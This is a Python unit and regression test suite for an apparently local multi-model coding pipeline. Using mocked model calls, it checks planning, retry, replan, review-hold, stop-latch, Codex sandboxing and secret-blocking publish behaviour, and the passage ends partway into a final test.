#!/usr/bin/env python3
"""
test_qwen_team.py - Automated unit & security regression suite for qwen_agent, qwen_team, and qwen_team_ui.
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
import qwen_agent  # noqa: E402
import qwen_team  # noqa: E402
import qwen_team_ui  # noqa: E402


def _init_temp_git_repo(base_dir: Path, with_origin: bool = True) -> tuple[Path, Path | None]:
    repo = base_dir / "repo"
    repo.mkdir(parents=True, exist_ok=True)
    subprocess.run(["git", "init", "-b", "main", str(repo)], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.email", "test@example.com"], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.name", "Test User"], check=True, capture_output=True)
    (repo / "src").mkdir(exist_ok=True)
    (repo / "tests").mkdir(exist_ok=True)
    (repo / "src" / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
    (repo / "tests" / "test_app.py").write_text(
        "import unittest\nfrom src.app import add\nclass T(unittest.TestCase):\n    def test_add(self):\n        self.assertEqual(add(1, 2), 3)\n",
        encoding="utf-8",
    )
    subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(repo), "commit", "-m", "initial"], check=True, capture_output=True)

    origin_bare: Path | None = None
    if with_origin:
        origin_bare = base_dir / "origin.git"
        subprocess.run(["git", "init", "--bare", str(origin_bare)], check=True, capture_output=True)
        subprocess.run(["git", "-C", str(repo), "remote", "add", "origin", str(origin_bare)], check=True, capture_output=True)
        subprocess.run(["git", "-C", str(repo), "push", "-u", "origin", "main"], check=True, capture_output=True)
    return repo, origin_bare


def _no_proxy_request(
    url: str,
    method: str = "GET",
    headers: dict[str, str] | None = None,
    body: dict[str, Any] | None = None,
) -> tuple[int, str]:
    data = json.dumps(body).encode("utf-8") if body is not None else None
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=5) as resp:
            return resp.status, resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as exc:
        with exc:
            return exc.code, exc.read().decode("utf-8", errors="replace")


class TestQwenTeamPipeline(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="qwen_team_test_"))
        self.lock_path = self.tmp / ".gpu.lock"
        self.stop_path = self.tmp / "STOP"
        self.recent_path = self.tmp / ".recent.json"

    def tearDown(self) -> None:
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_happy_path_draft_pr(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=True)
        plan_json = json.dumps(
            {
                "summary": "Add sub function",
                "subtasks": ["Add sub to src/app.py"],
                "allowed_files": ["src/app.py"],
                "validation_command": "python -m unittest discover -s tests",
                "estimated_context_tokens": 5000,
            }
        )
        review_json = json.dumps(
            {
                "decision": "APPROVE",
                "summary": "Looks clean",
                "issues": [],
                "pr_title": "feat: add sub helper",
                "pr_body": "## Summary\nAdded sub helper.",
            }
        )
        ask_responses = iter([{"content": plan_json}, {"content": review_json}])
        read_only_calls: list[bool] = []

        def fake_coding_task(**kwargs: Any) -> dict[str, Any]:
            read_only_calls.append(bool(kwargs.get("read_only", False)))
            ws = Path(kwargs["workspace_dir"])
            if kwargs.get("model_profile") == "qwen3.8-flash-next":
                p = ws / "src" / "app.py"
                p.write_text(p.read_text(encoding="utf-8") + "\ndef sub(a, b):\n    return a - b\n", encoding="utf-8")
                return {
                    "model": "Qwen3.8-Flash-Next",
                    "summary": "Added sub",
                    "files_changed": ["src/app.py"],
                    "validation": {"passed": True, "exit_code": 0, "output": "Ran 1 test in 0.01s\n\nOK"},
                    "hit_max_iterations": False,
                }
            return {
                "model": kwargs.get("model") or "Qwen4-35B-A3B",
                "summary": "Done",
                "files_changed": [],
                "validation": {"passed": True, "exit_code": 0, "output": "Ran 1 test in 0.01s\n\nOK"} if not kwargs.get("read_only") else None,
                "hit_max_iterations": False,
            }

        real_run_tree = qwen_agent._run_process_tree

        def fake_run_tree(cmd: Any, **kwargs: Any) -> dict[str, Any]:
            if isinstance(cmd, list) and cmd and "gh" in str(cmd[0]).lower():
                return {"exit_code": 0, "stdout": "https://github.com/org/repo/pull/42\n", "stderr": "", "timed_out": False}
            return real_run_tree(cmd, **kwargs)

        with (
            mock.patch.object(qwen_team, "_deterministic_validation", return_value={"passed": True, "exit_code": 0, "output": "Ran 1 test in 0.01s\n\nOK"}),
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=lambda **kw: next(ask_responses)),
            mock.patch.object(qwen_agent, "run_coding_task", side_effect=fake_coding_task),
            mock.patch.object(qwen_team, "resolve_gh_exe", return_value="gh.exe"),
            mock.patch.object(qwen_agent, "_run_process_tree", side_effect=fake_run_tree),
        ):
            res = qwen_team.run_pipeline(
                task="Add sub function",
                workspace_dir=repo,
                local_only=False,
                no_pr=False,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="happy01",
            )

        self.assertEqual(res["status"], "completed")
        self.assertEqual(res["pr_url"], "https://github.com/org/repo/pull/42")
        self.assertTrue(read_only_calls[0])  # Planner exploration is read-only
        self.assertEqual(read_only_calls, [True, False])  # Planner and Coder only; Reviewer sees pinned evidence
        timeline = json.loads((repo / ".qwen-team" / "runs" / "happy01" / "state.json").read_text(encoding="utf-8"))["timeline"]
        self.assertEqual([step["stage"] for step in timeline], ["init", "plan", "code_attempt_1", "test_attempt_1", "review", "publish"])
        self.assertEqual(timeline[2]["model"], "Qwen3.8-Flash-Next")
        self.assertTrue(all(step.get("ended_at") for step in timeline))
        self.assertEqual(timeline[-1]["outcome"], "Completed")

    def test_code_test_retry_passes_on_attempt_2(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=False)
        plan_json = json.dumps(
            {
                "summary": "Fix add",
                "subtasks": ["Update src/app.py"],
                "allowed_files": ["src/app.py"],
                "validation_command": "pytest",
                "estimated_context_tokens": 3000,
            }
        )
        review_json = json.dumps({"decision": "APPROVE", "summary": "OK", "issues": [], "pr_title": "fix", "pr_body": "ok"})
        ask_responses = iter([{"content": plan_json}, {"content": review_json}])
        code_calls = {"n": 0}

        def fake_coding_task(**kwargs: Any) -> dict[str, Any]:
            ws = Path(kwargs["workspace_dir"])
            prof = kwargs.get("model_profile")
            if prof == "qwen3.8-flash-next":
                code_calls["n"] += 1
                (ws / "src" / "app.py").write_text(f"# attempt {code_calls['n']}\ndef add(a, b): return a + b\n", encoding="utf-8")
                return {"model": "Qwen3.8-Flash-Next", "summary": "edited", "files_changed": ["src/app.py"], "hit_max_iterations": False}
            return {"model": "Qwen4-35B-A3B", "summary": "inspected", "files_changed": []}

        with (
            mock.patch.object(qwen_team, "_deterministic_validation", side_effect=[{"passed": False, "exit_code": 1, "output": "AssertionError: wrong sum"}, {"passed": True, "exit_code": 0, "output": "Ran 1 test in 0.01s\n\nOK"}]),
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=lambda **kw: next(ask_responses)),
            mock.patch.object(qwen_agent, "run_coding_task", side_effect=fake_coding_task),
        ):
            res = qwen_team.run_pipeline(
                task="Fix add",
                workspace_dir=repo,
                no_pr=True,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="retry01",
            )

        self.assertEqual(res["status"], "completed")
        self.assertEqual(code_calls["n"], 2)

    def test_replan_resets_worktree_and_cleans_unallowed_file(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=False)
        plan1 = {
            "summary": "Plan 1",
            "subtasks": ["Edit src/app.py"],
            "allowed_files": ["src/app.py"],
            "validation_command": "pytest",
            "estimated_context_tokens": 3000,
        }
        triage_replan = {
            "root_cause_category": "plan_gap",
            "decision": "REPLAN",
            "root_cause_summary": "Need src/helper.py too",
            "reset_before_codex": True,
            "updated_plan": {
                "summary": "Plan 2",
                "subtasks": ["Create src/helper.py", "Edit src/app.py"],
                "allowed_files": ["src/app.py", "src/helper.py"],
                "validation_command": "pytest",
            },
        }
        review_ok = {"decision": "APPROVE", "summary": "Clean after replan", "issues": [], "pr_title": "fix", "pr_body": "ok"}
        ask_responses = iter(
            [{"content": json.dumps(plan1)}, {"content": json.dumps(triage_replan)}, {"content": json.dumps(review_ok)}]
        )
        code_calls = {"n": 0}
        junk_existed_on_replan = {"exists": None}

        def fake_coding_task(**kwargs: Any) -> dict[str, Any]:
            ws = Path(kwargs["workspace_dir"])
            prof = kwargs.get("model_profile")
            if prof == "qwen3.8-flash-next":
                code_calls["n"] += 1
                if code_calls["n"] == 1:
                    (ws / "broken_junk.tmp").write_text("stale junk", encoding="utf-8")
                    (ws / "src" / "app.py").write_text("# broken1\n", encoding="utf-8")
                elif code_calls["n"] == 2:
                    (ws / "src" / "app.py").write_text("# broken2\n", encoding="utf-8")
                else:
                    junk_existed_on_replan["exists"] = (ws / "broken_junk.tmp").exists()
                    (ws / "src" / "helper.py").write_text("VAL = 1\n", encoding="utf-8")
                return {"model": "Qwen3.8-Flash-Next", "summary": "coded", "files_changed": ["src/app.py"], "hit_max_iterations": False}
            if prof == "qwen3.8-27b":
                if code_calls["n"] <= 2:
                    return {
                        "model": "Qwen3.8-27B",
                        "summary": "fail",
                        "files_changed": [],
                        "validation": {"passed": False, "exit_code": 1, "output": f"Error {code_calls['n']}"},
                    }
                return {
                    "model": "Qwen3.8-27B",
                    "summary": "pass",
                    "files_changed": [],
                    "validation": {"passed": True, "exit_code": 0, "output": "1 passed in 0.02s"},
                }
            return {"model": "Qwen4-35B-A3B", "summary": "read", "files_changed": []}

        with (
            mock.patch.object(qwen_team, "_deterministic_validation", side_effect=[{"passed": False, "exit_code": 1, "output": "AssertionError: missing helper"}, {"passed": False, "exit_code": 1, "output": "ValueError: incompatible design"}, {"passed": True, "exit_code": 0, "output": "1 passed in 0.02s"}]),
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=lambda **kw: next(ask_responses)),
            mock.patch.object(qwen_agent, "run_coding_task", side_effect=fake_coding_task),
        ):
            res = qwen_team.run_pipeline(
                task="Add helper",
                workspace_dir=repo,
                no_pr=True,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="replan01",
            )

        self.assertEqual(res["status"], "completed")
        self.assertFalse(junk_existed_on_replan["exists"])  # Worktree reset cleaned broken_junk.tmp!

    def test_confirmation_bias_identical_plan_forces_codex_and_post_codex_one_way_hold(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=False)
        plan1 = {
            "summary": "Plan 1",
            "subtasks": ["Edit src/app.py"],
            "allowed_files": ["src/app.py"],
            "validation_command": "",
            "estimated_context_tokens": 3000,
        }
        # Triage attempts REPLAN with identical plan -> confirmation-bias guard MUST force ESCALATE to Codex
        triage_same = {
            "root_cause_category": "plan_gap",
            "decision": "REPLAN",
            "root_cause_summary": "Same plan",
            "reset_before_codex": False,
            "updated_plan": plan1,
        }
        # Post-Codex Reviewer returns REVISE -> MUST route directly to HOLD (never back to Coder or 2nd Codex)
        post_codex_rev = {"decision": "REVISE", "summary": "Still needs manual check", "issues": ["edge case"]}
        ask_responses = iter(
            [{"content": json.dumps(plan1)}, {"content": json.dumps(triage_same)}, {"content": json.dumps(post_codex_rev)}]
        )
        codex_cmds: list[list[str]] = []
        coder_calls = {"n": 0}

        def fake_coding_task(**kwargs: Any) -> dict[str, Any]:
            if kwargs.get("model_profile") == "qwen3.8-flash-next":
                coder_calls["n"] += 1
                return {"model": "Qwen3.8-Flash-Next", "summary": "fail", "files_changed": [], "hit_max_iterations": True}
            return {"model": "Qwen4-35B-A3B", "summary": "inspected", "files_changed": []}

        real_run_tree = qwen_agent._run_process_tree

        def fake_run_tree(cmd: Any, **kwargs: Any) -> dict[str, Any]:
            if isinstance(cmd, list) and cmd and "codex" in str(cmd[0]).lower():
                codex_cmds.append(cmd)
                output = Path(cmd[cmd.index("--output-last-message") + 1])
                output.write_text(json.dumps({"summary": "fixture edit", "edits": [
                    {"path": "src/app.py", "content": "# fixture patch\ndef add(a, b):\n    return a + b\n"},
                ]}), encoding="utf-8")
                return {"exit_code": 0, "stdout": "codex ok", "stderr": "", "timed_out": False}
            return real_run_tree(cmd, **kwargs)

        with (
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=lambda **kw: next(ask_responses)),
            mock.patch.object(qwen_agent, "run_coding_task", side_effect=fake_coding_task),
            mock.patch.object(qwen_team, "resolve_codex_cmd", return_value=r"C:\fake\codex.cmd"),
            mock.patch.object(qwen_team, "codex_chatgpt_auth", return_value=True),
            mock.patch.object(qwen_agent, "_run_process_tree", side_effect=fake_run_tree),
        ):
            res = qwen_team.run_pipeline(
                task="Complex task",
                workspace_dir=repo,
                local_only=False,
                no_pr=True,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="codex01",
                codex_model="gpt-6.2-sol",
                codex_reasoning_effort="high",
            )

        self.assertEqual(res["status"], "unverified")
        self.assertEqual(len(codex_cmds), 1)
        self.assertEqual(coder_calls["n"], 1)  # Never looped back to local Coder after Codex!
        cmd = codex_cmds[0]
        self.assertEqual(cmd[cmd.index("--ask-for-approval") + 1], "never")
        self.assertIn("--ephemeral", cmd)
        self.assertNotIn("--add-dir", cmd)
        self.assertEqual(cmd[cmd.index("--sandbox") + 1], "read-only")
        self.assertIn("--output-schema", cmd)
        self.assertIn('forced_login_method="chatgpt"', cmd)
        self.assertNotIn("--full-auto", cmd)
        self.assertIn("-m", cmd)
        self.assertEqual(cmd[cmd.index("-m") + 1], "gpt-6.2-sol")
        self.assertIn("-c", cmd)
        self.assertEqual(cmd[cmd.index("-c") + 1], 'model_reasoning_effort="high"')

    def test_reviewer_revise_cap_routes_to_hold(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=False)
        plan1 = {"summary": "P", "subtasks": ["S"], "allowed_files": ["src/app.py"], "validation_command": "pytest", "estimated_context_tokens": 1000}
        revise = {"decision": "REVISE", "summary": "Fix style", "issues": ["style"]}
        ask_responses = iter(
            [{"content": json.dumps(plan1)}, {"content": json.dumps(revise)}, {"content": json.dumps(revise)}]
        )
        coder_calls = {"n": 0}

        def fake_coding_task(**kwargs: Any) -> dict[str, Any]:
            if kwargs.get("model_profile") == "qwen3.8-flash-next":
                coder_calls["n"] += 1
            return {
                "model": kwargs.get("model") or "Qwen4-35B-A3B",
                "summary": "ok",
                "files_changed": [],
                "validation": {"passed": True, "exit_code": 0, "output": "1 passed in 0.01s"} if not kwargs.get("read_only") else None,
                "hit_max_iterations": False,
            }

        with (
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=lambda **kw: next(ask_responses)),
            mock.patch.object(qwen_agent, "run_coding_task", side_effect=fake_coding_task),
        ):
            res = qwen_team.run_pipeline(
                task="Style task",
                workspace_dir=repo,
                no_pr=True,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="revcap01",
            )

        self.assertEqual(res["status"], "held")
        self.assertEqual(coder_calls["n"], 2)  # Initial + 1 revision pass, then HOLD

    def test_runner_qa_does_not_load_a_fallback_tester(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=False)
        plan1 = {"summary": "P", "subtasks": ["S"], "allowed_files": ["src/app.py"], "validation_command": "pytest", "estimated_context_tokens": 1000}
        approve = {"decision": "APPROVE", "summary": "OK", "issues": [], "pr_title": "ok", "pr_body": "ok"}
        ask_responses = iter([{"content": json.dumps(plan1)}, {"content": json.dumps(approve)}])
        tester_models: list[str] = []

        def fake_coding_task(**kwargs: Any) -> dict[str, Any]:
            if kwargs.get("allowed_file_globs"):
                tester_models.append(str(kwargs.get("model")))
            return {
                "model": kwargs.get("model") or "Qwen4-35B-A3B",
                "summary": "ok",
                "files_changed": [],
                "validation": {"passed": True, "exit_code": 0, "output": "1 passed in 0.01s"} if not kwargs.get("read_only") else None,
                "hit_max_iterations": False,
            }

        def fake_installed(prof: str) -> bool:
            return prof != "qwen3.8-27b"

        with (
            mock.patch.object(qwen_team, "_deterministic_validation", return_value={"passed": True, "exit_code": 0, "output": "1 passed in 0.01s"}),
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", side_effect=fake_installed),
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=lambda **kw: next(ask_responses)),
            mock.patch.object(qwen_agent, "run_coding_task", side_effect=fake_coding_task),
        ):
            res = qwen_team.run_pipeline(
                task="Fallback test",
                workspace_dir=repo,
                no_pr=True,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="fb27b01",
            )

        self.assertEqual(res["status"], "completed")
        self.assertEqual(tester_models, [])
        state = json.loads((repo / ".qwen-team" / "runs" / "fb27b01" / "state.json").read_text(encoding="utf-8"))
        self.assertNotIn("tester_fallback", state)
        self.assertEqual(state.get("verified_test_count"), 1)

    def test_stop_latch_halts_pipeline(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=False)
        self.stop_path.write_text("STOP\n", encoding="utf-8")
        with mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path):
            res = qwen_team.run_pipeline(
                task="Halted task",
                workspace_dir=repo,
                no_pr=True,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="stop01",
            )
        self.assertEqual(res["status"], "stopped")

    def test_resume_after_post_codex_pause_enforces_one_way_gate(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=False)
        wt = qwen_team.prepare_worktree(repo, run_id="rescodex01", use_worktree=True)
        run_dir = repo / ".qwen-team" / "runs" / "rescodex01"
        run_dir.mkdir(parents=True, exist_ok=True)
        state = {
            "run_id": "rescodex01",
            "task": "Resume post codex",
            "repo_dir": str(repo),
            "workspace_dir": wt["workspace_dir"],
            "branch": wt["branch"],
            "base_ref": wt["base_ref"],
            "base_sha": wt["base_sha"],
            "use_worktree": True,
            "worktree_gitdir": wt["worktree_gitdir"],
            "local_only": False,
            "start_codex": False,
            "no_pr": True,
            "status": "paused",
            "stage": "post_codex_review",
            "plan": {"summary": "P", "subtasks": ["S"], "allowed_files": ["src/app.py"], "validation_command": ""},
            "codex_calls": 1,
            "codex_succeeded": True,
            "post_codex_validation_passed": False,
            "replan_count": 0,
            "review_rev_count": 0,
            "cycle_attempt": 2,
            "total_code_attempts": 2,
        }
        qwen_team.atomic_write_json(run_dir / "state.json", state)
        coder_called = {"flag": False}

        def fake_coding_task(**kwargs: Any) -> dict[str, Any]:
            if kwargs.get("model_profile") == "qwen3.8-flash-next":
                coder_called["flag"] = True
            return {"model": "Qwen4-35B-A3B", "summary": "reviewed", "files_changed": []}

        # Even if post-Codex Reviewer returns APPROVE, post_codex_validation_passed=False MUST HOLD and NEVER call Coder!
        with (
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "ask_qwen", return_value={"content": json.dumps({"decision": "APPROVE", "summary": "ok"})}),
            mock.patch.object(qwen_agent, "run_coding_task", side_effect=fake_coding_task),
        ):
            res = qwen_team.resume_pipeline(repo, "rescodex01", lock_path=self.lock_path, stop_latch_path=self.stop_path)

        self.assertEqual(res["status"], "held")
        self.assertFalse(coder_called["flag"])

    def test_publish_blocks_untracked_subdir_secret_and_allows_removed_secret(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp, with_origin=False)
        wt = qwen_team.prepare_worktree(repo, run_id="pubsec01", use_worktree=True)
        ws = Path(wt["workspace_dir"])
        run_dir = repo / ".qwen-team" / "runs" / "pubsec01"
        run_dir.mkdir(parents=True, exist_ok=True)
        (ws / "nested_dir").mkdir()
        (ws / "nested_dir" / ".env").write_text("SECRET=1\n", encoding="utf-8")

        ctx = qwen_team.RunContext(
            run_id="pubsec01",
            task="test secret subdir",
            repo_dir=repo,
            workspace_dir=ws,
            run_dir=run_dir,
            branch=wt["branch"],
            base_ref=wt["base_ref"],
            base_sha=wt["base_sha"],
            use_worktree=True,
            worktree_gitdir=wt["worktree_gitdir"],
            extra_env={},
            policy=qwen_team.load_policy(),
            no_pr=True,
            stop_latch_path=self.stop_path,
            state={"status": "running", "stage": "publish", "verification_status": "verified", "verified_test_count": 1, "validation_policy_version": qwen_team.VALIDATION_POLICY_VERSION},
        )
        with mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path):
            res = qwen_team.stage_publish_pr(ctx)
        self.assertEqual(res["status"], "held")
        self.assertIn(".env", res["reason"])

        # Verify .qwen-team/ run artifacts are excluded from _list_porcelain_files (--no-worktree safety)
        (ws / ".qwen-team" / "runs" / "x").mkdir(parents=True, exist_ok=True)
        (ws / ".qwen-team" / "runs" / "x" / "state.json").write_text("{}", encoding="utf-8")
        porcelain_paths = [p for _, p in qwen_team._list_porcelain_files(ws)]
        self.assertFalse(any(p.startswith(".qwen-team") for p in porcelain_paths))

    def test_pre_upgrade_result_cannot_publish(self) -> None:
        state = {"verification_status": "verified", "verified_test_count": 1}
        ctx = mock.Mock(state=state)
        with mock.patch.object(qwen_team, "_git") as git:
            result = qwen_team.stage_publish_pr(ctx)
        git.assert_not_called()
        self.assertEqual(result["status"], "unverified")
        self.assertIn("current validation policy", result["reason"])

    def test_missing_validation_command_marks_unverified_local_and_post_codex(self) -> None:
        # 1. Local path without validation_command -> Unverified, never publishes
        repo, _ = _init_temp_git_repo(self.tmp / "local_unv", with_origin=False)
        plan_no_val = {
            "summary": "Edit without tests",
            "subtasks": ["Edit src/app.py"],
            "allowed_files": ["src/app.py"],
            "validation_command": "",
            "estimated_context_tokens": 1000,
        }
        with (
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", return_value={"content": json.dumps(plan_no_val)}),
            mock.patch.object(
                qwen_agent,
                "run_coding_task",
                return_value={"model": "Qwen4-35B-A3B", "summary": "done", "files_changed": [], "validation": None, "hit_max_iterations": False},
            ),
            mock.patch.object(qwen_team, "stage_publish_pr") as pub_mock,
        ):
            res = qwen_team.run_pipeline(
                task="No validation local",
                workspace_dir=repo,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="unvlocal01",
            )
        self.assertEqual(res["status"], "unverified")
        self.assertEqual(res["verification_status"], "unverified")
        pub_mock.assert_not_called()

        # 2. Post-Codex path without validation_command even with APPROVE -> Unverified, never publishes
        repo2, _ = _init_temp_git_repo(self.tmp / "codex_unv", with_origin=False)
        approve = {"decision": "APPROVE", "summary": "Looks ok", "issues": [], "pr_title": "ok", "pr_body": "ok"}
        ask_iter = iter([{"content": json.dumps(plan_no_val)}, {"content": json.dumps(approve)}])
        real_run_tree = qwen_agent._run_process_tree

        def fake_run_tree(cmd: Any, **kwargs: Any) -> dict[str, Any]:
            if isinstance(cmd, list) and cmd and "codex" in str(cmd[0]).lower():
                output = Path(cmd[cmd.index("--output-last-message") + 1])
                output.write_text(json.dumps({"summary": "fixture edit", "edits": [
                    {"path": "src/app.py", "content": "# fixture patch\ndef add(a, b):\n    return a + b\n"},
                ]}), encoding="utf-8")
                return {"exit_code": 0, "stdout": "codex ok", "stderr": "", "timed_out": False}
            return real_run_tree(cmd, **kwargs)

        with (
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=lambda **kw: next(ask_iter)),
            mock.patch.object(
                qwen_agent,
                "run_coding_task",
                return_value={"model": "Qwen4-35B-A3B", "summary": "ok", "files_changed": [], "hit_max_iterations": False},
            ),
            mock.patch.object(qwen_team, "resolve_codex_cmd", return_value=r"C:\fake\codex.cmd"),
            mock.patch.object(qwen_team, "codex_chatgpt_auth", return_value=True),
            mock.patch.object(qwen_agent, "_run_process_tree", side_effect=fake_run_tree),
            mock.patch.object(qwen_team, "stage_publish_pr") as pub_mock2,
        ):
            res2 = qwen_team.run_pipeline(
                task="No validation codex",
                workspace_dir=repo2,
                local_only=False,
                start_codex=True,
                no_pr=False,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="unvcodex01",
            )
        self.assertEqual(res2["status"], "unverified")
        self.assertEqual(res2["verification_status"], "unverified")
        pub_mock2.assert_not_called()

    def test_default_is_local_only_and_no_pr_and_preflight_failure_recorded(self) -> None:
        repo, _ = _init_temp_git_repo(self.tmp / "defaults_repo", with_origin=True)
        # 1. Default run_pipeline uses local_only=True and no_pr=True (no gh push/PR, no Codex even on huge context)
        plan_json = json.dumps(
            {
                "summary": "Small edit",
                "subtasks": ["Edit src/app.py"],
                "allowed_files": ["src/app.py"],
                "validation_command": "pytest",
                "estimated_context_tokens": 999999,
            }
        )
        review_json = json.dumps({"decision": "APPROVE", "summary": "OK", "issues": [], "pr_title": "ok", "pr_body": "ok"})
        ask_iter = iter([{"content": plan_json}, {"content": review_json}])
        with (
            mock.patch.object(qwen_team, "_deterministic_validation", return_value={"passed": True, "exit_code": 0, "output": "1 passed in 0.01s"}),
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "_prewarm_profile", side_effect=lambda ctx, prof: qwen_agent.MODEL_PROFILES[prof]["alias"]),
            mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
            mock.patch.object(qwen_agent, "ask_qwen", side_effect=lambda **kw: next(ask_iter)),
            mock.patch.object(
                qwen_agent,
                "run_coding_task",
                return_value={
                    "model": "Qwen4-35B-A3B",
                    "summary": "ok",
                    "files_changed": [],
                    "validation": {"passed": True, "exit_code": 0, "output": "1 passed in 0.01s"},
                    "hit_max_iterations": False,
                },
            ),
            mock.patch.object(qwen_team, "stage_codex_escalate") as codex_mock,
            mock.patch.object(qwen_team, "resolve_gh_exe") as gh_mock,
        ):
            res = qwen_team.run_pipeline(
                task="Default local-only no-pr",
                workspace_dir=repo,
                skip_doctor=True,
                lock_path=self.lock_path,
                stop_latch_path=self.stop_path,
                run_id="defsafe01",
            )
        self.assertEqual(res["status"], "completed")
        self.assertIsNone(res["pr_url"])
        codex_mock.assert_not_called()
        gh_mock.assert_not_called()

        # 2. Preflight doctor failure records Failed run with reason in state.json & recent_runs
        with (
            mock.patch.object(qwen_team, "RECENT_RUNS_PATH", self.recent_path),
            mock.patch.object(qwen_team, "run_doctor", return_value={"ok": False, "errors": ["VRAM too low"], "warnings": [], "checks": {}}),
        ):
            with self.assertRaises(RuntimeError) as exc_ctx:
                qwen_team.run_pipeline(
                    task="Preflight fail task",
                    workspace_dir=repo,
                    skip_doctor=False,
                    lock_path=self.lock_path,
                    stop_latch_path=self.stop_path,
                    run_id="prefail01",
                )
        self.assertIn("VRAM too low", str(exc_ctx.exception))
        recent = json.loads(self.recent_path.read_text(encoding="utf-8"))
        failed_entries = [r for r in recent if r.get("run_id") == "prefail01"]
        self.assertEqual(len(failed_entries), 1)
        self.assertEqual(failed_entries[0]["status"], "failed")
        self.assertEqual(failed_entries[0]["stage"], "preflight")
        self.assertIn("VRAM too low", failed_entries[0]["error"])
        state = json.loads((repo / ".qwen-team" / "runs" / "prefail01" / "state.json").read_text(encoding="utf-8"))
        self.assertEqual(state["status"], "failed")
        self.assertIn("VRAM too low", state["error"])

    def test_zero_test_exit_zero_blocked_and_repo_config_pinned(self) -> None:
        # 1. Local path: exit_code=0 with "Ran 0 tests" MUST be Unverified and never publish
